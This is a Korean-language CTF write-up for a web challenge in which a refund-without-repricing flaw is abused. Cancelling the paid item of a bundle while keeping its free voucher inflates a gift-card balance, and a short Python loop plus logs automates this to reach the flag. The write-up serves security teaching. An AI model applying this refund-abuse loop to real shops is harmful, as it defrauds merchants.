# Cancel Culture

- 분야: Web (도메인: fin)
- 점수: 123
- 플래그: `LISATHON{r3fund_b3f0r3_r3pr1c3_s1l3nt_c4ptur3_f41l}`
- 풀이 시각: 노트 계획 시각 00:32 UTC(09:32 KST), 완료 시각 미기록
- 원본 기록: `web/cancelculture/notes.md`, `log.txt`, `run.txt`

## 문제 요약

`https://cancelculture.ctf.schlisa.org`. 번들 상품(케이스 $100 + 무료 $100 바우처)을 산 뒤 부분 취소할 때의 재가격 책정 로직 결함을 이용해 기프트카드 잔액을 $10,000까지 불리면 `POST /flag`가 플래그를 준다. 세션은 `X-Session` 헤더로 구분한다.

## 핵심 원리

환불을 먼저 하고 재가격 책정(re-price)을 빠뜨린 비즈니스 로직 결함이다.

- 번들에서 케이스(CASE-01)만 취소하면 케이스 가격 $100이 전액 환불된다.
- 그런데 번들 할인으로 공짜였던 바우처를 정가로 다시 청구하지 않고, 바우처는 계속 사용 가능(`voucher_still_redeemable: true`)하다.
- 따라서 "번들 구매 → 케이스 취소 → 바우처 사용" 한 사이클마다 잔액이 $100씩 늘어난다.

## 풀이 과정

1. 1사이클 수동 검증(`log.txt`, 도우미 `req.sh`):
   - `POST /pay {"sku":"BUNDLE-01"}` → 주문과 바우처 발급, 잔액 -100
   - `POST /cancel-item {"order":..., "sku":"CASE-01"}` → `refunded 100`, `voucher_still_redeemable: true`
   - `POST /redeem {"code": 바우처}` → +100. 사이클당 순이익 +$100(100 → 200).
2. 배수 버그가 있는지 확인했지만 모두 막혀 있었다.
   - 같은 품목 이중 취소: "already canceled"
   - 바우처 이중 사용: "voucher already redeemed"
   - GOLD-100(무료 품목) 직접 취소: "free item cannot be canceled directly"
   - 순서를 바꿔(redeem 후 cancel) 해도 환불은 100 그대로였다(잔액 300).
3. 번들 하나당 +100, 요청 3회가 최선이었다. 배가 전략을 써도 총 요청 수는 같으므로 단순 반복으로 자동화했다(97사이클, 약 291요청, 0.4초 간격, 오류 없음).
4. 잔액 10000 도달 후 `POST /flag` 응답에서 플래그를 얻었다.

풀이 스크립트(`solve.py` 핵심):

```python
bal = r("GET", "/balance")["gift_card"]
while bal < 10000:
    p = r("POST", "/pay", {"sku": "BUNDLE-01"})
    c = r("POST", "/cancel-item", {"order": p["order"], "sku": "CASE-01"})
    v = r("POST", "/redeem", {"code": p["voucher"]})
    bal = v["gift_card"]
print(json.dumps(r("POST", "/flag")))
```

`r()`은 요청마다 0.4초 쉬고 `X-Session` 헤더를 붙여 JSON으로 보낸다.

## 재현 명령

```bash
py -3.13 -I solve.py <session>
```

세션 인자를 생략하면 새 uuid4를 쓴다. 수동 1사이클은 `source req.sh; r POST /pay '{"sku":"BUNDLE-01"}'` 식으로 한다.

## 검증

`run.txt`(시작 잔액 300, 수동 검증 뒤 이어서 실행):

```
session b15d858e-2bc7-45a9-a282-174914e25423 start 300.0
3007497bf2 100.0 400.0
...
606a1f0f42 100.0 10000.0
{"flag": "LISATHON{r3fund_b3f0r3_r3pr1c3_s1l3nt_c4ptur3_f41l}", "gift_card": 0.0}
```

플래그는 응답 원문에서 그대로 추출해 `flag.txt`에 저장했다.

## 전체 스크립트

- `web/cancelculture/solve.py`
- 수동 요청 도우미: `web/cancelculture/req.sh`
- 로그: `log.txt`(수동 1사이클), `run.txt`(자동화), `flag.txt`
